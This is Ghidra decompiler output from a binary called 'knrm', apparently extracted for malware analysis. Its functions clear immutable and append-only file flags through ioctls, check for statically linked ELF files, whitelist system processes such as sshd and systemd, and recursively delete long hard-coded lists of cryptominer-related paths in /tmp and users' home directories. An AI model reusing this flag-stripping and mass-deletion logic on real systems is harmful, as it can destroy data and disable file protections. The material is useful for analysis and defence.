/*
 * knrm: chattr, controllo ELF statico, whitelist e cancellazioni
 * Estratto da decompiled/a8c6ea842d9bd64d_knrm_x64.c (Ghidra 11.4.3), senza libc.
 */

// ---------------------------------------------------------
// Function: FUN_004002ca @ 004002ca
// ---------------------------------------------------------

void FUN_004002ca(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8,
                 char *param_9,undefined8 param_10,undefined8 param_11,undefined8 param_12,
                 undefined8 param_13,undefined8 param_14)

{
  char in_AL;
  long lVar1;
  undefined4 *puVar2;
  undefined8 uVar3;
  undefined4 local_d0;
  undefined4 local_cc;
  undefined1 *local_c8;
  undefined1 *local_c0;
  undefined1 local_b8 [8];
  undefined8 local_b0;
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
    local_88 = param_1;
    local_78 = param_2;
    local_68 = param_3;
    local_58 = param_4;
    local_48 = param_5;
    local_38 = param_6;
    local_28 = param_7;
    local_18 = param_8;
  }
  local_b0 = param_10;
  local_a8 = param_11;
  local_a0 = param_12;
  local_98 = param_13;
  local_90 = param_14;
  FUN_00409e01(PTR_DAT_0061c0c0);
  local_d0 = 8;
  local_cc = 0x30;
  local_c8 = &stack0x00000008;
  local_c0 = local_b8;
  FUN_00408d5a(PTR_DAT_0061c0b8,param_9,&local_d0);
  if (*param_9 != '\0') {
    lVar1 = FUN_0040abd0(param_9);
    if (param_9[lVar1 + -1] == ':') {
      puVar2 = (undefined4 *)FUN_00407ae3();
      uVar3 = FUN_0040b494(*puVar2);
      FUN_0040865e(PTR_DAT_0061c0b8,&DAT_00413f60,uVar3);
    }
  }
  FUN_00409eca(10,PTR_DAT_0061c0b8);
                    /* WARNING: Subroutine does not return */
  FUN_0040cae7(2);
}


// ---------------------------------------------------------
// Function: FUN_004003f9 @ 004003f9
// ---------------------------------------------------------

void FUN_004003f9(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8,
                 char *param_9,undefined8 param_10,undefined8 param_11,undefined8 param_12,
                 undefined8 param_13,undefined8 param_14)

{
  char in_AL;
  long lVar1;
  undefined4 *puVar2;
  undefined8 uVar3;
  undefined4 local_d0;
  undefined4 local_cc;
  undefined1 *local_c8;
  undefined1 *local_c0;
  undefined1 local_b8 [8];
  undefined8 local_b0;
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
    local_88 = param_1;
    local_78 = param_2;
    local_68 = param_3;
    local_58 = param_4;
    local_48 = param_5;
    local_38 = param_6;
    local_28 = param_7;
    local_18 = param_8;
  }
  local_b0 = param_10;
  local_a8 = param_11;
  local_a0 = param_12;
  local_98 = param_13;
  local_90 = param_14;
  FUN_00409e01(PTR_DAT_0061c0c0);
  local_d0 = 8;
  local_cc = 0x30;
  local_c8 = &stack0x00000008;
  local_c0 = local_b8;
  FUN_00408d5a(PTR_DAT_0061c0b8,param_9,&local_d0);
  if (*param_9 != '\0') {
    lVar1 = FUN_0040abd0(param_9);
    if (param_9[lVar1 + -1] == ':') {
      puVar2 = (undefined4 *)FUN_00407ae3();
      uVar3 = FUN_0040b494(*puVar2);
      FUN_0040865e(PTR_DAT_0061c0b8,&DAT_00413f60,uVar3);
    }
  }
  FUN_00409eca(10,PTR_DAT_0061c0b8);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400521 @ 00400521
// ---------------------------------------------------------

void FUN_00400521(undefined8 param_1)

{
  int iVar1;
  int local_bc;
  undefined1 local_b8 [24];
  uint local_a0;
  undefined8 local_20;
  ulong local_18;
  int local_c;
  
  iVar1 = FUN_00406a12(param_1,local_b8);
  if (((iVar1 == 0) && ((local_a0 & 0xf000) != 0x8000)) && ((local_a0 & 0xf000) != 0x4000)) {
    FUN_004003f9("lstat() problem:");
  }
  else {
    local_c = FUN_0040695a(param_1,0x800);
    if (local_c != -1) {
      local_bc = 0;
      iVar1 = FUN_00406a27(local_c,0x80086601,&local_bc);
      if (iVar1 == -1) {
        FUN_004003f9("ioctl(EXT2_IOC_GETFLAGS) on %s failed:",param_1);
        FUN_00406dbd(local_c);
      }
      else {
        local_18 = (ulong)local_bc;
        local_20 = 0x30;
        if ((local_18 & 0x30) != 0) {
          local_18 = local_18 & 0xffffffffffffffcf;
          FUN_004085bd("%s has flags %lX\n",param_1,local_18);
          local_bc = (int)local_18;
          iVar1 = FUN_00406a27(local_c,0x40086602,&local_bc);
          if (iVar1 == -1) {
            FUN_004003f9("ioctl(EXT2_IOC_SETFLAGS) on %s failed:",param_1);
          }
        }
        FUN_00406dbd(local_c);
      }
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0040069b @ 0040069b
// ---------------------------------------------------------

undefined8 FUN_0040069b(undefined8 param_1)

{
  int iVar1;
  undefined8 uVar2;
  int *piVar3;
  int local_448;
  char local_444;
  uint local_42c;
  long local_428;
  ushort local_41e;
  ushort local_41c;
  ushort local_412;
  ushort local_410;
  int *local_38;
  int *local_28;
  ulong local_20;
  long local_18;
  int local_10;
  int local_c;
  
  local_18 = FUN_00408495(param_1,&DAT_00413fdf);
  if (local_18 == 0) {
    FUN_004003f9("fopen(%s) failed:",param_1);
    uVar2 = 2;
  }
  else {
    local_20 = FUN_00409fb3(&local_448,1,0x400,local_18);
    FUN_0040820e(local_18);
    if (local_20 < 0x34) {
      FUN_004003f9("File %s is too small to be ELF.",param_1);
      uVar2 = 2;
    }
    else {
      iVar1 = FUN_0040b1eb(&local_448,&DAT_00414018,4);
      if (iVar1 == 0) {
        if (local_444 == '\x01') {
          local_28 = &local_448;
          if (local_20 < (uint)local_41e * (uint)local_41c + local_42c) {
            FUN_004003f9("File %s is too small.",param_1);
            uVar2 = 2;
          }
          else {
            for (local_c = 0; local_c < (int)(uint)local_41c; local_c = local_c + 1) {
              piVar3 = (int *)((long)&local_448 +
                              (ulong)local_42c + (long)(int)((uint)local_41e * local_c));
              if ((*piVar3 == 2) || (*piVar3 == 3)) {
                return 1;
              }
            }
            uVar2 = 0;
          }
        }
        else if (local_444 == '\x02') {
          if (local_20 < 0x40) {
            FUN_004003f9("File %s is too small.",param_1);
            uVar2 = 2;
          }
          else {
            local_38 = &local_448;
            if (local_20 < (ulong)((int)((uint)local_412 * (uint)local_410) + local_428)) {
              FUN_004003f9("File %s is too small.",param_1);
              uVar2 = 2;
            }
            else {
              for (local_10 = 0; local_10 < (int)(uint)local_410; local_10 = local_10 + 1) {
                piVar3 = (int *)((long)&local_448 + local_428 + (int)((uint)local_412 * local_10));
                if ((*piVar3 == 2) || (*piVar3 == 3)) {
                  return 1;
                }
              }
              uVar2 = 0;
            }
          }
        }
        else {
          FUN_004003f9("Can\'t get bitness of %s.",param_1);
          uVar2 = 2;
        }
      }
      else {
        FUN_004003f9("File %s is not ELF.",param_1);
        uVar2 = 2;
      }
    }
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_00400980 @ 00400980
// ---------------------------------------------------------

undefined8 FUN_00400980(undefined8 param_1)

{
  long lVar1;
  undefined **ppuVar2;
  undefined8 *puVar3;
  undefined8 local_d8 [25];
  uint local_c;
  
  ppuVar2 = &PTR_s_bin_busybox_00414180;
  puVar3 = local_d8;
  for (lVar1 = 0x19; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar3 = *ppuVar2;
    ppuVar2 = ppuVar2 + 1;
    puVar3 = puVar3 + 1;
  }
  local_c = 0;
  while( true ) {
    if (0x18 < local_c) {
      return 0;
    }
    lVar1 = FUN_0040af6f(param_1,local_d8[(int)local_c]);
    if (lVar1 != 0) break;
    local_c = local_c + 1;
  }
  return 1;
}


// ---------------------------------------------------------
// Function: FUN_004009f3 @ 004009f3
// ---------------------------------------------------------

undefined8 FUN_004009f3(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  long lVar2;
  char *local_48 [7];
  uint local_c;
  
  iVar1 = FUN_0040acb1(param_2,"/usr/sbin/sshd");
  if (((iVar1 != 0) && (iVar1 = FUN_0040acb1(param_2,"/sbin/sshd"), iVar1 != 0)) &&
     (iVar1 = FUN_0040acb1(param_2,"/usr/lib/systemd/systemd"), iVar1 != 0)) {
    local_48[0] = "firefox";
    local_48[1] = "dhpcd";
    local_48[2] = "Web Content";
    local_48[3] = "kodi.bin";
    local_48[4] = "aswm";
    local_48[5] = "astask";
    local_c = 0;
    while( true ) {
      if (5 < local_c) {
        return 0;
      }
      lVar2 = FUN_0040af6f(param_1,local_48[(int)local_c]);
      if (lVar2 != 0) break;
      local_c = local_c + 1;
    }
    return 1;
  }
  return 1;
}


// ---------------------------------------------------------
// Function: FUN_00400aba @ 00400aba
// ---------------------------------------------------------

undefined8 FUN_00400aba(undefined8 param_1)

{
  int iVar1;
  
  FUN_00400521(param_1);
  iVar1 = FUN_004084d5(param_1);
  if (iVar1 != 0) {
    FUN_004003f9("remove(%s) failed:",param_1);
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00400b0a @ 00400b0a
// ---------------------------------------------------------

void FUN_00400b0a(undefined8 param_1)

{
  int iVar1;
  int local_28 [7];
  int local_c;
  
  local_c = 4;
  iVar1 = FUN_00406d6d(7,local_28);
  if (iVar1 == 0) {
    local_c = local_28[0] + -10;
    if (local_c < 4) {
      local_c = 4;
    }
  }
  else {
    FUN_004003f9("getrlimit failed:");
  }
  FUN_00407ad1(param_1,FUN_00400aba,local_c,9);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400b77 @ 00400b77
// ---------------------------------------------------------

void FUN_00400b77(void)

{
  long lVar1;
  undefined **ppuVar2;
  undefined8 *puVar3;
  undefined8 local_188 [47];
  uint local_c;
  
  ppuVar2 = &PTR_s__tmp__x_00414580;
  puVar3 = local_188;
  for (lVar1 = 0x2e; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar3 = *ppuVar2;
    ppuVar2 = ppuVar2 + 1;
    puVar3 = puVar3 + 1;
  }
  for (local_c = 0; local_c < 0x2e; local_c = local_c + 1) {
    FUN_00400b0a(local_188[(int)local_c]);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400bc9 @ 00400bc9
// ---------------------------------------------------------

void FUN_00400bc9(void)

{
  undefined4 uVar1;
  int iVar2;
  ulong uVar3;
  undefined1 local_1098 [4112];
  long local_88 [4];
  char *local_68 [9];
  long local_20;
  long local_18;
  uint local_10;
  uint local_c;
  
  local_68[0] = ".configrc";
  local_68[1] = ".system";
  local_68[2] = ".ttp";
  local_68[3] = ".tmp00";
  local_68[4] = ".bashtemp";
  local_68[5] = "minerv3";
  local_68[6] = ".configrc4";
  local_68[7] = ".configrc7";
  local_68[8] = ".local/.X11";
  local_88[0] = 0;
  local_88[1] = 0;
  local_88[2] = 0;
  local_88[0] = FUN_0040c8bb(&DAT_00414742);
  uVar1 = FUN_00406a0a();
  local_18 = FUN_00407dd2(uVar1);
  if ((local_18 != 0) && (*(long *)(local_18 + 0x20) != 0)) {
    if (local_88[0] == 0) {
      local_88[0] = *(long *)(local_18 + 0x20);
    }
    else {
      iVar2 = FUN_0040acb1(local_88[0],*(undefined8 *)(local_18 + 0x20));
      if (iVar2 != 0) {
        local_88[1] = *(undefined8 *)(local_18 + 0x20);
      }
    }
  }
  for (local_c = 0; local_88[(int)local_c] != 0; local_c = local_c + 1) {
    for (local_10 = 0; local_10 < 9; local_10 = local_10 + 1) {
      FUN_004086ed(local_1098,0x1001,"%s/%s",local_88[(int)local_c],local_68[(int)local_10]);
      FUN_00400b0a(local_1098);
    }
  }
  FUN_00407fc4();
  while( true ) {
    local_20 = FUN_00408134();
    if (local_20 == 0) break;
    if (*(long *)(local_20 + 0x20) != 0) {
      uVar3 = FUN_0040abd0(*(undefined8 *)(local_20 + 0x20));
      if (1 < uVar3) {
        for (local_c = 0; local_c < 9; local_c = local_c + 1) {
          FUN_004086ed(local_1098,0x1001,"%s/%s",*(undefined8 *)(local_20 + 0x20),
                       local_68[(int)local_c]);
          FUN_00400b0a(local_1098);
        }
      }
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400db7 @ 00400db7
// ---------------------------------------------------------

void FUN_00400db7(void)

{
  long lVar1;
  undefined **ppuVar2;
  undefined8 *puVar3;
  undefined8 local_2a8 [83];
  uint local_c;
  
  ppuVar2 = &PTR_s__etc_newinit_sh_00414ca0;
  puVar3 = local_2a8;
  for (lVar1 = 0x53; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar3 = *ppuVar2;
    ppuVar2 = ppuVar2 + 1;
    puVar3 = puVar3 + 1;
  }
  for (local_c = 0; local_c < 0x53; local_c = local_c + 1) {
    FUN_00400521(local_2a8[(int)local_c]);
    FUN_004068f2(local_2a8[(int)local_c]);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400e1e @ 00400e1e
// ---------------------------------------------------------

void FUN_00400e1e(void)

{
  undefined4 uVar1;
  int iVar2;
  ulong uVar3;
  undefined1 local_10a8 [4112];
  long local_98 [4];
  char *local_78 [11];
  long local_20;
  long local_18;
  uint local_10;
  uint local_c;
  
  local_78[0] = ".cache/.kswapd";
  local_78[1] = "xmra64";
  local_78[2] = "pty";
  local_78[3] = "sysem";
  local_78[4] = "systma";
  local_78[5] = "pty3";
  local_78[6] = "pty4";
  local_78[7] = "pty10";
  local_78[8] = "Formula.x86";
  local_78[9] = ".config/cron/perfcc";
  local_78[10] = ".X0-lock";
  local_98[0] = 0;
  local_98[1] = 0;
  local_98[2] = 0;
  local_98[0] = FUN_0040c8bb(&DAT_00414742);
  uVar1 = FUN_00406a0a();
  local_18 = FUN_00407dd2(uVar1);
  if ((local_18 != 0) && (*(long *)(local_18 + 0x20) != 0)) {
    if (local_98[0] == 0) {
      local_98[0] = *(long *)(local_18 + 0x20);
    }
    else {
      iVar2 = FUN_0040acb1(local_98[0],*(undefined8 *)(local_18 + 0x20));
      if (iVar2 != 0) {
        local_98[1] = *(undefined8 *)(local_18 + 0x20);
      }
    }
  }
  for (local_c = 0; local_98[(int)local_c] != 0; local_c = local_c + 1) {
    for (local_10 = 0; local_10 < 0xb; local_10 = local_10 + 1) {
      FUN_004086ed(local_10a8,0x1001,"%s/%s",local_98[(int)local_c],local_78[(int)local_10]);
      FUN_00400521(local_10a8);
      FUN_004068f2(local_10a8);
    }
  }
  FUN_00407fc4();
  while( true ) {
    local_20 = FUN_00408134();
    if (local_20 == 0) break;
    if (*(long *)(local_20 + 0x20) != 0) {
      uVar3 = FUN_0040abd0(*(undefined8 *)(local_20 + 0x20));
      if (1 < uVar3) {
        for (local_c = 0; local_c < 0xb; local_c = local_c + 1) {
          FUN_004086ed(local_10a8,0x1001,"%s/%s",*(undefined8 *)(local_20 + 0x20),
                       local_78[(int)local_c]);
          FUN_00400521(local_10a8);
          FUN_004068f2(local_10a8);
        }
      }
    }
  }
  return;
}
